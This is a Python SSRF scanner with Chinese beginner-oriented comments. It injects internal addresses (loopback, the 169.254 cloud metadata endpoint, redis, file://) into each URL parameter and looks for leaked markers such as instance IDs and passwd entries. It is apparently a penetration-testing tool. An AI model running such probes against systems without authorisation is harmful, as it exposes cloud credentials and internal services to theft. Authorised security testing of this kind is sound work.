# -*- coding: utf-8 -*-
"""ssrf_scan.py —— SSRF 服务端请求伪造（小白版：只填一个 URL）

思路：参数本该是"外网地址"，你偏给它内网地址。
如果服务器替你访问了 127.0.0.1 / 云元数据 / redis，页面上会露出别人的东西。
  云元数据 -> ami-id、instance-id
  内网面板 -> Internal Dashboard 之类
  redis    -> redis_version
  file 协议 -> root:x
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from vuln_common import *   # noqa: F401,F403

EXTRA = [
    ("内网面板", re.compile(r"(Internal Dashboard|admin panel)", re.I)),
    ("目录列表", re.compile(r"<title>Index of /", re.I)),
]


def scan(args):
    p = mk_probe(args)
    if not args.quiet:
        info(param_line(p))
    rows = []
    for param in p.params:
        base = p.baseline(param)
        if base.status == 0:
            bad("参数 %s 请求失败，跳过" % param)
            continue
        hit = False
        for name, pl in SSRF_PAYLOADS:
            if args.target == "cloud" and "169.254" not in pl:
                continue
            if args.target == "internal" and not ("127.0.0.1" in pl or "localhost" in pl
                                                 or "2130706433" in pl):
                continue
            r = p.send(param, pl)
            if r.status == 0:
                continue
            mark, got = find_mark(r.text, SSRF_MARKS)
            if not mark:
                mark, got = find_mark(r.text, EXTRA)
            if mark:
                rows.append(verdict("high", "ssrf", "SSRF（%s）" % mark, param, pl, got))
                ok("%s：%s 打到了 %s" % (param, name, mark))
                hit = True
                break
        if not hit:
            warn("%s：内网地址都没反应" % param)
    return rows


def main():
    ap = base_parser("SSRF 扫描：只填 --url，自动试内网/云元数据地址")
    ap.add_argument("--target", default="all", choices=["all", "cloud", "internal"],
                    help="all=全试；cloud=只试云元数据；internal=只试回环")
    a = ap.parse_args()
    return done(scan(a), a, "SSRF 结论")


if __name__ == "__main__":
    sys.exit(main())
